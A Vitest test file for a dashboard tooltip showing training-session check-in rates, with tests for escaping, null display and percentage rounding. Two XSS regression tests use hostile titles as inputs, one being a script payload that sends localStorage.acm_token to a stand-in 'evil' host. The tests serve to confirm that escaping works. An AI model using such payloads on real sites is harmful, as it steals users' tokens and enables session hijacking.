import { describe, expect, it } from 'vitest'

import type { SessionRateRow } from '@/api/dashboard'

import { formatRate, ratePercent, sessionRateTooltip } from './tooltip'

const row = (over: Partial<SessionRateRow> = {}): SessionRateRow => ({
  session_id: 1,
  title: '周三训练',
  scheduled_at: null,
  created_at: '2026-11-19T00:00:00Z',
  checked_in: 4,
  roster_size: 5,
  rate: 0.8,
  ...over,
})

describe('sessionRateTooltip', () => {
  it('正常数据:包含标题、签到/应到、签到率', () => {
    const html = sessionRateTooltip(row())
    expect(html).toContain('周三训练')
    expect(html).toContain('签到 4 / 应到 5')
    expect(html).toContain('签到率 80.0%')
  })

  it('【XSS 回归】恶意标题不会产生可执行标签', () => {
    const html = sessionRateTooltip(row({ title: '<img src=x onerror=alert(document.domain)>' }))
    // 唯一允许存在的标签是我们自己拼的 <br/>:去掉它们之后,不应再有任何 < 或 >
    const withoutOurBr = html.split('<br/>').join('')
    expect(withoutOurBr).not.toMatch(/[<>]/)
    expect(html).toContain('&lt;img src=x onerror=alert(document.domain)&gt;')
  })

  it('【XSS 回归】闭合标签 + script 载荷同样被中和', () => {
    const evil = '</div><script>fetch("//evil/"+localStorage.acm_token)</script>'
    const html = sessionRateTooltip(row({ title: evil }))
    expect(html.split('<br/>').join('')).not.toMatch(/[<>"]/)
  })

  it('undefined(悬停位置无数据)返回空串而不是抛错', () => {
    expect(sessionRateTooltip(undefined)).toBe('')
  })
})

describe('formatRate', () => {
  it('null → "—"', () => expect(formatRate({ rate: null })).toBe('—'))
  it('0 → 0.0%(与 null 区分:没人来 ≠ 无意义)', () => expect(formatRate({ rate: 0 })).toBe('0.0%'))
  it('超员不截断', () => expect(formatRate({ rate: 4 })).toBe('400.0%'))
  it('1/3 的展示:保留一位小数', () => expect(formatRate({ rate: 1 / 3 })).toBe('33.3%'))
})

describe('ratePercent / formatRate 取整一致性(图、表格、tooltip 共用同一条路径)', () => {
  it('反例 23/80=0.2875:浮点下 0.2875*100 是 28.749999999999996,toFixed 得 28.7;统一后图/表都是 28.8', () => {
    const rate = 23 / 80
    expect((rate * 100).toFixed(1)).toBe('28.7') // 旧的表格写法确实会得到 28.7(锁住问题真实存在)
    expect(ratePercent(rate)).toBe(28.8)
    expect(formatRate({ rate })).toBe('28.8%')
    // 图上的值与表格显示的值必须是同一个数
    expect(formatRate({ rate })).toBe(`${ratePercent(rate).toFixed(1)}%`)
  })

  it('遍历 roster 1..400 × 签到 0..2×roster:图的数值与表格文本在全部组合上一致', () => {
    let mismatches = 0
    for (let roster = 1; roster <= 400; roster++) {
      for (let n = 0; n <= 2 * roster; n++) {
        const rate = n / roster
        if (formatRate({ rate }) !== `${ratePercent(rate).toFixed(1)}%`) mismatches++
      }
    }
    expect(mismatches).toBe(0)
  })

  it('tooltip 里的签到率文本与 formatRate 一致', () => {
    const rate = 23 / 80
    const html = sessionRateTooltip(row({ rate, checked_in: 23, roster_size: 80 }))
    expect(html).toContain('签到率 28.8%')
  })
})
